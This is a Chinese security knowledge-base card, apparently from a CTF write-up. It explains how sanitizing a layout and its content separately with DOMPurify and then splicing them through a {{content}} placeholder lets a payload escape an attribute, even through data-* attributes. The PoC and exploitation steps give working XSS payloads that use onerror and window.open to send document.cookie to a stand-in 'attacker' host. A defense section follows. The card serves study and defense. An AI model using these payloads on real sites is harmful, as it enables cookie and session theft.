---
id: web-generic-xss-dompurify-placeholder-splice-attribute-injection
title: DOMPurify 分开净化后经服务端 {{content}} 占位符拼进属性：布局/内容两段各自安全、拼接后属性逃逸 XSS
type: scenario
domain: web
path: web/generic/xss
technique: dompurify-placeholder-splice-attribute-context-injection
tags:
- web
- xss
- dompurify
- sanitizer-bypass
- attribute-injection
- template
- placeholder
- data-attribute
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1032
  verified_at: '2026-12-10T07:40:31+08:00'
  notes: '已对照原文 baby layout/safe layout 两段与图01/02核对：layout 与 content 分别经 DOMPurify.sanitize 后在服务端用 layout.replace({{content}}, sanitizedContent) 拼接；layout 放 <img src="{{content}}">，content 用 x" onerror="window.open(...) 先闭合属性；safe layout 以 ALLOWED_ATTR: [] 后利用 data-* 默认保留（ALLOW_DATA_ATTR 未关）改走 <img data-id="{{content}}"> 逃逸，均与原文 PoC 逐字一致；生成 Post 时替换（先 /api/layout 后 /api/post）的顺序要点正确；bot 的 FLAG 为非 HttpOnly Cookie 也符合原文 visit.js。dedup 除自匹配外仅有 related（DOMPurify mXSS、属性逃逸、DOM Clobbering 等），非同链。未验证点：未实际启动 bot 复现外带；其余图片为页面/版本截图策略性未读。无 sources/source_url。'
url: /docs/web/generic/xss/web-generic-xss-dompurify-placeholder-splice-attribute-injection/
draft: false
kb_aliases:
- 模板占位符拼接绕过 DOMPurify
- 先净化后拼接
- layout content 分离净化
- ALLOWED_ATTR 空数组仍保留 data-*
- data-id 属性逃逸
- DOMPurify 属性上下文注入
---

## 一句话结论

当应用把用户可控的 `layout` 和 `content` **分别**用 DOMPurify 净化，再在服务端用 `layout.replace("{{content}}", sanitizedContent)` 拼接成最终 HTML 时，两段单独看都无害，但 content 被放进 layout 的属性值位置，其中的引号会把属性闭合、注入 `onerror` 等事件属性；即使布局净化时用 `ALLOWED_ATTR: []` 删干净属性，`data-*` 属性默认仍被保留，攻击者可让占位符落在自定义 data 属性里完成同样的逃逸。

## 原理

- DOMPurify 的保证只对"整段输入在某一 HTML 上下文中解析出的树"成立；把两段各自净化后的字符串再做**字符串拼接**，等于让 content 从"文本/元素上下文"迁移到 layout 的"属性值上下文"，净化时的上下文假设失效。
- 布局 `<img src="{{content}}">` 先被净化：`{{content}}` 只是普通属性文本，`img` 本身合法；content `x" onerror="alert(114)` 先被净化：它没有标签，作为纯文本返回时引号原样保留。服务端拼接后得到 `<img src="x" onerror="alert(114)">`，浏览器按属性解析 → 事件处理器执行。
- `ALLOWED_ATTR: []` 只清空属性白名单中的普通属性，DOMPurify 对 `data-*` 有独立开关 `ALLOW_DATA_ATTR`（默认 true），所以 `<img data-id="{{content}}">` 的 `data-id` 被保留；content `x" src="x" onerror="alert(114)` 拼接后从 data-id 中逃逸，新增 `src`/`onerror`。
- 触发点是**生成 Post 时**的替换而不是请求时渲染：必须先把恶意布局存入（`/api/layout`），再发内容（`/api/post`）触发拼接；顺序弄反则不生效。
- 该缺陷与 DOMPurify 版本无关，属于"sanitize→splice→render"流程设计错误。

## 触发条件

- 服务端把布局与内容分开净化、再用占位符/字符串替换拼接成最终 HTML 并在页面渲染；
- 占位符出现在可被浏览器解析为属性的位置（`src="{{content}}"`、`data-*="{{content}}"` 等）；
- DOMPurify 默认允许 `data-*`（`ALLOW_DATA_ATTR` 未关）或布局中有可保留的属性承载占位符；
- 攻击者可分别控制布局与内容（本例为匿名 session 的 post/layout 接口）。

## 利用步骤

1. 观察接口顺序：先 `POST /api/layout` 提交布局，再 `POST /api/post` 提交内容，服务端在 post 阶段执行 `layout.replace(/\{\{content\}\}/g, sanitizedContent)`。
2. 提交布局 `<img src="{{content}}">`（或属性受限时用 `<img data-id="{{content}}">`）。
3. 提交内容 `x" onerror="window.open('http://attacker/?p='+document.cookie)`。
4. 访问生成的 `/post/<id>`，内容中的引号闭合属性，`onerror` 触发，Cookie（本例 bot 的 FLAG 写在非 HttpOnly Cookie）被外带。

## PoC

```text
# 第一题（无 ALLOWED_ATTR 限制）
layout : <img src="{{content}}">
content: x" onerror="window.open('http://attacker:9999/?p='+document.cookie)

# safe layout（ALLOWED_ATTR: []，data-* 默认仍允许）
layout : <img data-id="{{content}}">
content: x" src="x" onerror="window.open('http://attacker:9999/?p='+document.cookie)
```

## 变体与关联

- 布局/内容也分别经过 `ALLOW_DATA_ATTR: false`、`ALLOW_ARIA_ATTR: false` 后，属性注入面被堵死，需转向 DOMPurify 解析器级 mXSS（见同批 DOMPurify mXSS 卡）。
- 变体：占位符在 `<script>var x='{{content}}'</script>`、URL 属性、style 属性中拼接，分别导致 JS 字符串逃逸、javascript: 协议、CSS 注入。
- 根因同类：把"已净化片段"当"安全片段"再做二次字符串拼装（模板引擎 replace、format、字符串加法）。

## 检测与防御

- 防御：不要在净化后用字符串替换拼 HTML；先拼接完整模板再整体净化，或用结构化渲染（把 content 作为文本节点/属性值由框架转义）；对布局模板也做完整上下文校验；关闭 `ALLOW_DATA_ATTR`/`ALLOW_ARIA_ATTR` 并不能修复上下文迁移问题。
- 检测：布局接口出现 `{{content}}` 位于属性值内的模板、内容接口出现裸引号 + 事件属性样式文本，随后 post 页面加载触发外联请求。
